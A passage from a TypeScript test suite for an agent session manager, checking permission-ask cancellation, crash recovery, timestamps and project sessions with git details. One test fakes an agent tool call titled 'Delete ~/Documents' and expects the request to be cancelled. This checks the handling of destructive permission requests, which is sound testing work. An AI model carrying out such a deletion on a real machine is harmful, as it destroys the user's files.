    const outcome = two.r.lent.get("agent:main:main").ask({ toolCall: { title: "Delete ~/Documents" }, options });
    await expect(two.st.answer(MAIN, old.id, "allow-once")).rejects.toMatchObject({ status: 409, body: { reason: "AskGone" } });
    await two.st.closeAll();
    expect(await outcome).toEqual({ outcome: "cancelled" });
  });

  it("after the runtime's program ended, the next answers are shown, and the history is not shown twice", async () => {
    seed({ "agent:main:main": { updatedAt: "2026-12-14T10:00:00.000Z", messages: [{ role: "user", text: "Hi" }, { role: "assistant", text: "Hello" }] } });
    const st = createSessions({ home: HOME, spaces, git, stateFile: join(HOME, "kept-crash.json"),
      runtime: { machine: () => "openclaw", bound: () => "openclaw", answers: (i: string, v: string) => rt.answers(i, v, "apply"), call: (i: string, v: string, x: any, c: any) => rt.call(i, v, x, "apply", c), locate: () => null } });
    const off = await st.subscribe(MAIN, () => {});
    for (const text of ["one", "crash now", "two", "three"]) {
      await st.send(MAIN, text);
      const end = Date.now() + 8000;
      while ((await st.get(MAIN)).session.state) { if (Date.now() > end) throw new Error("not in time"); await new Promise(r => setTimeout(r, 15)); }
    }
    expect((await st.get(MAIN)).items.map((i: any) => [i.kind, i.text])).toEqual([["owner", "Hi"], ["agent", "Hello"], ["owner", "one"], ["agent", "Heard: one"],
      ["owner", "crash now"], ["owner", "two"], ["agent", "Heard: two"], ["owner", "three"], ["agent", "Heard: three"]]);
    off();
    await st.closeAll();
  });

  it("a turn of a session that already holds the most items is still read as answered", async () => {
    const r = fakeRuntime();
    const load = r.api.call;
    const checked: string[] = [];
    const api = { ...r.api, call: async (id: string, v: string, i: any, ctx: any) => { const out = await load(id, v, i, ctx); if (v === "session.load") for (let n = 0; n < S.MAX_ITEMS; n++) ctx.update({ sessionUpdate: "tool_call", toolCallId: `t${n}`, title: "Read" }); return out; } };
    const st = createSessions({ home: HOME, runtime: api, spaces, git, checked: async (_: string, said: string) => { checked.push(said); }, stateFile: join(HOME, "kept-long.json") });
    await st.send(MAIN, "x");
    await until(() => r.turns.has("agent:main:main"));
    r.lent.get("agent:main:main").update({ sessionUpdate: "agent_message_chunk", content: { type: "text", text: "Done" } });
    r.turns.get("agent:main:main")!({ stop: "end_turn" });
    await until(() => checked.length > 0);
    expect(checked).toEqual(["Done"]);
    await st.closeAll();
  });

  it("the owner's words carry the time they came in, not the time the runtime took to open the session", async () => {
    const r = fakeRuntime();
    let at = Date.parse("2026-12-24T05:51:49.000Z");
    const slow = { ...r.api, call: async (id: string, verb: string, input: any, ctx: any) => { const out = await r.api.call(id, verb, input, ctx); if (verb === "session.new" || verb === "session.load") at += 6000; return out; } };
    const st = createSessions({ home: HOME, runtime: slow, spaces, git, graceMs: 30, now: () => new Date(at), stateFile: join(HOME, "kept-slow.json") });
    const { session } = await st.create({ space: "atelier", agent: { chart: "press", agent: "scribe" }, text: "ping ?" });
    expect((await st.get(session.id)).items[0]).toMatchObject({ kind: "owner", at: "2026-12-24T05:51:49.000Z" });
    const sent = new Date(at).toISOString();
    await st.send(MAIN, "ping ?");
    expect((await st.get(MAIN)).items.filter((i: any) => i.kind === "owner").at(-1)).toMatchObject({ text: "ping ?", at: sent });
    await st.closeAll();
  });

  it("starts a session in a project: its folder is kept, its row says the project and git", async () => {
    const { r, st } = make();
    await expect(st.create({ space: "atelier", agent: { chart: "press", agent: "nobody" }, text: "x" })).rejects.toMatchObject({ status: 404, body: { reason: "NoAgent" } });
    await expect(st.create({ space: "nowhere", agent: { chart: "press", agent: "scribe" }, text: "x" })).rejects.toMatchObject({ status: 404, body: { reason: "NoSpace" } });
    await expect(st.create({ space: "atelier", agent: { chart: "press", agent: "scribe" }, project: "app", text: "x" })).rejects.toMatchObject({ status: 404, body: { reason: "NoProject" } });
    await expect(st.create({ space: "atelier", agent: { chart: "press", agent: "scribe" }, text: "x".repeat(16001) })).rejects.toMatchObject({ status: 400 });
    const { session } = await st.create({ space: "atelier", agent: { chart: "press", agent: "scribe" }, project: "site", text: "Change the prices for January on the prices page" });
    expect(session).toMatchObject({ space: "atelier", agent: { chart: "press", agent: "scribe" }, title: "Change the prices for January on the prices page", state: "running", project: { id: "site", title: "Site" }, git: { branch: "prices-january", added: 8, removed: 3 } });
    expect(S.runtimeSessionOf(session.id)).toBe("agent:atelier--scribe:alta-new");
    expect(r.log.find(l => l[0] === "session.new")[1]).toEqual({ agent: "atelier--scribe", cwd: project });
    expect((await st.changes(session.id)).files).toHaveLength(3);
    // stop cancels the turn and answers a waiting ask `cancelled`
    const outcome = r.lent.get("agent:atelier--scribe:alta-new").ask({ toolCall: { toolCallId: "c1", title: "Run" }, options: [{ optionId: "y", name: "Allow", kind: "allow_once" }] });
    await st.stop(session.id);
    expect(await outcome).toEqual({ outcome: "cancelled" });
    await until(() => st.heldCount() === 0);
    // the runtime lists it without its folder: the row still says the project
    r.rows.unshift({ id: "agent:atelier--scribe:alta-new", agent: "atelier--scribe", at: "2026-12-14T12:00:00.000Z" });
    const again = (await st.list({ space: "atelier", project: "site" })).sessions;
    expect(again).toHaveLength(1);
    expect(again[0]).toMatchObject({ title: "Change the prices for January on the prices page", project: { id: "site" }, git: { branch: "prices-january" } });
    expect(again[0].state).toBeUndefined();
    expect(await st.changes(MAIN)).toEqual({ branch: null, files: [] });
  });
});
